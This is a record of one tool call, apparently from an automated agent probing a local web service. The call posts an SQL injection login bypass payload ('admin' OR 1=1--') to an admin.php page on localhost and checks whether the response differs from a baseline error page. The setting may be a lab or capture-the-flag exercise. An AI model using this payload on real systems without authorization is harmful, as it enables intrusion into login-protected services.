# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, success if response differs from 702-byte baseline Invalid page","directly_call_identifier":"sqli_username_or_1=1_comment","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=admin' OR 1=1-- \u0026password=anything","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32810/admin.php"}}
```

